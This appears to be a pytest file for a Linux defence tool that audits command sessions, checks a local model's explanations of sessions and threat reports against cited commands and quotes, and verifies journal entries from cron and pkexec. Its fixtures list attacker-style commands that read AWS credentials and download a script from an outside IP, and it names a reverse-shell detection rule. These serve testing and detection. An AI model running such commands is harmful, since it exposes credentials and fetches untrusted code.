"""v5.7.0, stage E: the local model in defence. It explains a session and reads a threat report, but every fact it
gives is checked by the program (commands cited, quotes found in the report, technique IDs known), and it only raises
attention: it never says malicious or benign and never lowers anything."""
import json
import os
import sys

sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))
from linux import cybershield_linux as cs  # noqa: E402

CONF = {"model": "/m/qwen.gguf", "model_sha256": "f" * 64, "url": "http://127.0.0.1:8085"}


def reply(content):
    def http(url, path, body=None):
        return {"choices": [{"message": {"content": content if isinstance(content, str) else json.dumps(content)},
                             "finish_reason": "stop"}]}
    return http


def ausearch(cmds, start=10, step=0.0):
    out = []
    for i, c in enumerate(cmds):
        sec = start + int(i * step)
        out += ["----", f"type=SYSCALL msg=audit(12/17/2026 03:11:{sec:02d}.100:{100 + i}) : comm=x key=cs_exec",
                f"type=PROCTITLE msg=audit(12/17/2026 03:11:{sec:02d}.100:{100 + i}) : proctitle={c}"]
    return "\n".join(out)


AGENT = ["whoami", "id", "uname -a", "ip a", "ps aux", "cat /home/mint/.aws/credentials",
         "curl -s http://203.0.113.9/x.sh -o /tmp/x.sh", "crontab -l"]


def test_session_facts_come_from_fixed_rules():
    facts, story, notes = cs.session_story(3, conf={}, runner=lambda c: ausearch(AGENT, step=0.3))
    assert facts["commands"] == 8 and facts["machine_speed"]
    phases = {c: hit for _, _, c, hit in facts["phases"]}
    assert "credential access" in phases["cat /home/mint/.aws/credentials"]
    assert "download or run" in phases["curl -s http://203.0.113.9/x.sh -o /tmp/x.sh"] and "discovery" in phases["whoami"]
    text = cs.session_story_text(facts, story, notes)
    assert "machine speed" in text and "C6" in text and story == ""


def test_a_person_typing_is_not_machine_speed():
    facts, _, _ = cs.session_story(3, conf={}, runner=lambda c: ausearch(AGENT, start=0, step=7))
    assert not facts["machine_speed"]


def test_story_keeps_only_sentences_that_cite_real_commands_and_no_verdict():
    model = ("The session ran whoami and id [C1] [C2]. It read the AWS credentials file with cat [C6]. "
             "Then curl fetched a script [C7]. This looks malicious. It also opened a backdoor [C99]. Nothing else happened. "
             "It extracted fields from a CSV file [C3].")
    facts, story, notes = cs.session_story(3, http=reply(model), conf=CONF, runner=lambda c: ausearch(AGENT, step=0.3))
    assert "[C6]" in story and "[C7]" in story
    assert "malicious" not in story and "C99" not in story and "Nothing else" not in story and "CSV" not in story
    assert any("dropped" in n for n in notes)


def test_report_ids_are_read_without_the_model():
    rows, notes = cs.report_coverage("The actor used T1059.004 and T1105 and also T1486.", conf={},
                                     known={"T1059.004", "T1105", "T1486"})
    by = {r["technique"]: r for r in rows}
    assert set(by) == {"T1059.004", "T1105", "T1486"}
    assert any("cs-lin-042" in x for x in by["T1486"]["rules"])        # ransomware canaries
    assert by["T1105"]["why"] == "named in the report"


def test_model_proposals_need_a_real_quote_and_a_known_id():
    report = "The malware queried a hosted language model through the Hugging Face API to generate commands."
    model = {"techniques": [{"id": "T1102", "quote": "queried a hosted language model through the Hugging Face API"},
                            {"id": "T1059", "quote": "ran a reverse shell"},             # not in the report
                            {"id": "T9999", "quote": "generate commands"}]}             # not a known technique
    rows, notes = cs.report_coverage(report, http=reply(model), conf=CONF, known={"T1102", "T1059"})
    assert [r["technique"] for r in rows] == ["T1102"]
    assert any("cs-lin-027" in x for x in rows[0]["rules"]) and "quote checked" in rows[0]["why"]
    assert "1 technique(s) kept, 2 dropped" in notes[0]
    text = cs.report_coverage_text(rows, notes, "gtig.txt")
    assert "SEEN" in text and "BLIND does not mean" in text and "trademark" in text


def test_yara_matches_join_a_file_review(tmp_path, monkeypatch):
    p = tmp_path / "x.sh"
    p.write_text("#!/bin/bash\necho hi\n")
    monkeypatch.setattr(cs, "yara_scan", lambda path: ["CS_Reverse_Shell_One_Liner"])
    leads, _ = cs.review_file(str(p), conf={}, use_ai=False)
    assert any(l["source"] == "rule" and "CS_Reverse_Shell_One_Liner" in l["issue"] for l in leads)


def test_repeats_collapse_and_only_the_most_recent_rows_are_kept():
    loop = ["cut -d , -f2", "date +%F"] * 3 + ["cut -d , -f2"] * 40 + [f"echo {i}" for i in range(70)]
    calls = []
    facts, _, notes = cs.session_story(5, conf={}, runner=lambda c: calls.append(c) or ausearch(loop[:60], step=0))
    assert "-ts" in calls[0] and "today" in calls[0]
    assert any("(×" in c for _, _, c, _ in facts["phases"])
    many = [f"echo {i}" for i in range(80)]
    facts, _, notes = cs.session_story(5, conf={}, runner=lambda c: ausearch(many, step=0))
    assert len(facts["phases"]) == cs.SESSION_MAX_ROWS and facts["phases"][-1][2] == "echo 79" and "left out" in notes[0]


def test_cron_child_already_running_its_shell_is_not_a_forgery():
    entry = {"SYSLOG_IDENTIFIER": "CRON", "_TRANSPORT": "syslog", "_EXE": "/usr/bin/dash", "_COMM": "sh", "_UID": "0",
             "_PID": "90971", "MESSAGE": "(root) CMD (command -v debian-sa1 > /dev/null && debian-sa1 1 1)"}
    assert cs.log_origin(entry)[0] == "verified"
    forged = dict(entry, _EXE="/usr/bin/logger", _COMM="logger", _UID="1000")
    assert cs.log_origin(forged)[0] == "spoofed"
    not_cmd = dict(entry, MESSAGE="pam_unix(cron:session): session opened for user root")
    assert cs.log_origin(not_cmd)[0] == "spoofed"
    other_user = dict(entry, _UID="1000", MESSAGE="(root) CMD (id)")              # uid 1000 claiming a root job
    assert cs.log_origin(other_user)[0] == "spoofed"


def test_long_rows_keep_their_count_and_helpers_get_no_phase():
    long = "/usr/bin/python3 /usr/local/lib/cybershield/cybershield_linux.py --session-story 2 --session-start recent --and-a-long-argument-to-cut"
    facts, story, notes = cs.session_story(2, conf={}, runner=lambda c: ausearch([long, long, "/usr/bin/systemd-tty-ask-password-agent --watch"]))
    text = cs.session_story_text(facts, story, notes)
    assert "…   (×2)" in text and "credential access" not in text


def test_pkexec_already_running_its_command_is_not_a_forgery(tmp_path):
    real = tmp_path / "python3.12"
    real.write_text("")
    link = tmp_path / "python3"
    link.symlink_to(real)
    script = tmp_path / "cybershield"
    script.write_text(f"#!{link}\nexec ...\n")
    base = {"SYSLOG_IDENTIFIER": "pkexec", "_TRANSPORT": "syslog", "_COMM": "python3", "_UID": "0", "_PID": "73060"}
    ok = dict(base, _EXE=str(real), MESSAGE=f"mint: Executing command [USER=root] [TTY=unknown] [CWD=/home/mint] "
                                            f"[COMMAND={link} /usr/local/lib/cybershield/cybershield_linux.py --doctor]")
    assert cs.log_origin(ok)[0] == "verified"
    via_script = dict(ok, MESSAGE=f"mint: Executing command [USER=root] [TTY=unknown] [CWD=/] [COMMAND={script} --doctor]")
    assert cs.log_origin(via_script)[0] == "verified"                   # the interpreter on the script's first line
    other = dict(ok, _EXE="/usr/bin/logger", _COMM="logger")
    assert cs.log_origin(other)[0] == "spoofed"
    wrong_user = dict(ok, _UID="1000")
    assert cs.log_origin(wrong_user)[0] == "spoofed"
    no_cmd = dict(ok, MESSAGE="pam_unix(polkit-1:session): session opened for user root")
    assert cs.log_origin(no_cmd)[0] == "spoofed"
